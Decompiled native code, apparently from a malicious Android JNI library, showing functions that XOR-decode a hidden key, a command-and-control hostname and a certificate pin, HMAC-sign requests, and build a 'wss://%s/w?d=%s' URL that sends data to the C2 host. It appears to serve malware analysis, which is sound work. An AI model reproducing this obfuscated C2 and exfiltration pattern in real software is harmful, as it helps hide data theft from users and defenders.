// #### getHmacSignature (Ljava/lang/String;)Ljava/lang/String; @ 00100fc8

void jni_getHmacSignature(long *param_1,undefined8 param_2,undefined8 param_3)

{
  byte *pbVar1;
  char cVar2;
  long lVar3;
  undefined4 uVar4;
  char *pcVar5;
  size_t sVar6;
  long lVar7;
  char local_ca [32];
  undefined1 local_aa;
  byte local_89 [32];
  byte local_69 [32];
  undefined1 local_49;
  long local_48;
  
  lVar3 = tpidr_el0;
  local_48 = *(long *)(lVar3 + 0x28);
  pcVar5 = (char *)(**(code **)(*param_1 + 0x548))(param_1,param_3,0);
  if (pcVar5 == (char *)0x0) {
    if (*(long *)(lVar3 + 0x28) == local_48) {
                    /* WARNING: Could not recover jumptable at 0x00101140. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      (**(code **)(*param_1 + 0x538))(param_1,&UNK_00100811);
      return;
    }
  }
  else {
    lVar7 = 0;
    do {
      local_69[lVar7] = (&DAT_001008ab)[lVar7] ^ 0xa7;
      lVar7 = lVar7 + 1;
    } while (lVar7 != 0x20);
    local_49 = 0;
    uVar4 = __strlen_chk(local_69,0x21);
    sVar6 = strlen(pcVar5);
    FUN_00101574(local_69,uVar4,pcVar5,sVar6,local_89);
    (**(code **)(*param_1 + 0x550))(param_1,param_3,pcVar5);
    lVar7 = 0;
    pcVar5 = local_ca + 1;
    do {
      pbVar1 = local_89 + lVar7;
      lVar7 = lVar7 + 1;
      cVar2 = "0123456789abcdef"[(ulong)*pbVar1 & 0xf];
      pcVar5[-1] = "0123456789abcdef"[*pbVar1 >> 4];
      *pcVar5 = cVar2;
      pcVar5 = pcVar5 + 2;
    } while (lVar7 != 0x20);
    local_aa = 0;
    (**(code **)(*param_1 + 0x538))(param_1,local_ca);
    if (*(long *)(lVar3 + 0x28) == local_48) {
      return;
    }
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// #### getTimedHmacSignature (Ljava/lang/String;J)Ljava/lang/String; @ 00101148

void jni_getTimedHmacSignature
               (long *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  byte *pbVar1;
  char cVar2;
  long lVar3;
  int iVar4;
  char *pcVar5;
  size_t sVar6;
  undefined8 uVar7;
  long lVar8;
  int iVar9;
  char local_302 [32];
  undefined1 local_2e2;
  byte local_2c1 [32];
  undefined1 auStack_2a1 [512];
  undefined1 auStack_a1 [24];
  byte local_89 [32];
  undefined1 local_69;
  long local_68;
  
  lVar3 = tpidr_el0;
  local_68 = *(long *)(lVar3 + 0x28);
  pcVar5 = (char *)(**(code **)(*param_1 + 0x548))(param_1,param_3,0);
  if (pcVar5 == (char *)0x0) {
    if (*(long *)(lVar3 + 0x28) == local_68) {
                    /* WARNING: Could not recover jumptable at 0x00101334. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      (**(code **)(*param_1 + 0x538))(param_1,&UNK_00100811);
      return;
    }
  }
  else {
    lVar8 = 0;
    do {
      local_89[lVar8] = (&DAT_001008ab)[lVar8] ^ 0xa7;
      lVar8 = lVar8 + 1;
    } while (lVar8 != 0x20);
    local_69 = 0;
    FUN_00101ce0(auStack_a1,0x18,0x18,&DAT_001007ec,param_4);
    sVar6 = strlen(pcVar5);
    iVar4 = __strlen_chk(auStack_a1,0x18);
    iVar9 = (int)sVar6;
    __memcpy_chk(auStack_2a1,pcVar5,(long)iVar9,0x200);
    memcpy(auStack_2a1 + iVar9,auStack_a1,(long)iVar4);
    (**(code **)(*param_1 + 0x550))(param_1,param_3,pcVar5);
    uVar7 = __strlen_chk(local_89,0x21);
    FUN_00101574(local_89,uVar7,auStack_2a1,iVar4 + iVar9,local_2c1);
    lVar8 = 0;
    pcVar5 = local_302 + 1;
    do {
      pbVar1 = local_2c1 + lVar8;
      lVar8 = lVar8 + 1;
      cVar2 = "0123456789abcdef"[(ulong)*pbVar1 & 0xf];
      pcVar5[-1] = "0123456789abcdef"[*pbVar1 >> 4];
      *pcVar5 = cVar2;
      pcVar5 = pcVar5 + 2;
    } while (lVar8 != 0x20);
    local_2e2 = 0;
    (**(code **)(*param_1 + 0x538))(param_1,local_302);
    if (*(long *)(lVar3 + 0x28) == local_68) {
      return;
    }
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// #### getC2Host ()Ljava/lang/String; @ 0010133c

void jni_getC2Host(long *param_1)

{
  byte bVar1;
  long lVar2;
  long lVar3;
  byte local_68 [64];
  long local_28;
  
  lVar2 = tpidr_el0;
  lVar3 = 0;
  local_28 = *(long *)(lVar2 + 0x28);
  do {
    bVar1 = (&DAT_001009cc)[lVar3];
    local_68[lVar3] = bVar1 ^ 0xc3;
    if ((bVar1 ^ 0xc3) == 0) goto LAB_0010138c;
    lVar3 = lVar3 + 1;
  } while (lVar3 != 0x40);
  local_68[0x3f] = 0;
LAB_0010138c:
  (**(code **)(*param_1 + 0x538))(param_1,local_68);
  if (*(long *)(lVar2 + 0x28) != local_28) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}


// #### buildWsUrl (Ljava/lang/String;)Ljava/lang/String; @ 001013c0

void jni_buildWsUrl(long *param_1,undefined8 param_2,undefined8 param_3)

{
  byte bVar1;
  long lVar2;
  long lVar3;
  long lVar4;
  undefined1 auStack_288 [512];
  byte local_88 [64];
  long local_48;
  
  lVar2 = tpidr_el0;
  local_48 = *(long *)(lVar2 + 0x28);
  lVar3 = (**(code **)(*param_1 + 0x548))(param_1,param_3,0);
  if (lVar3 == 0) {
    if (*(long *)(lVar2 + 0x28) == local_48) {
                    /* WARNING: Could not recover jumptable at 0x001014e8. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      (**(code **)(*param_1 + 0x538))(param_1,&UNK_00100811);
      return;
    }
  }
  else {
    lVar4 = 0;
    do {
      bVar1 = (&DAT_001009cc)[lVar4];
      local_88[lVar4] = bVar1 ^ 0xc3;
      if ((bVar1 ^ 0xc3) == 0) goto LAB_0010143c;
      lVar4 = lVar4 + 1;
    } while (lVar4 != 0x40);
    local_88[0x3f] = 0;
LAB_0010143c:
    FUN_00101ce0(auStack_288,0x200,0x200,"wss://%s/w?d=%s",local_88,lVar3);
    (**(code **)(*param_1 + 0x550))(param_1,param_3,lVar3);
    (**(code **)(*param_1 + 0x538))(param_1,auStack_288);
    if (*(long *)(lVar2 + 0x28) == local_48) {
      return;
    }
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// #### getCertPin ()Ljava/lang/String; @ 001014f0

void jni_getCertPin(long *param_1)

{
  byte bVar1;
  long lVar2;
  long lVar3;
  byte local_68 [64];
  long local_28;
  
  lVar2 = tpidr_el0;
  lVar3 = 0;
  local_28 = *(long *)(lVar2 + 0x28);
  do {
    bVar1 = (&DAT_00100a0c)[lVar3];
    local_68[lVar3] = bVar1 ^ 0xd5;
    if ((bVar1 ^ 0xd5) == 0) goto LAB_00101540;
    lVar3 = lVar3 + 1;
  } while (lVar3 != 0x40);
  local_68[0x3f] = 0;
LAB_00101540:
  (**(code **)(*param_1 + 0x538))(param_1,local_68);
  if (*(long *)(lVar2 + 0x28) != local_28) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}


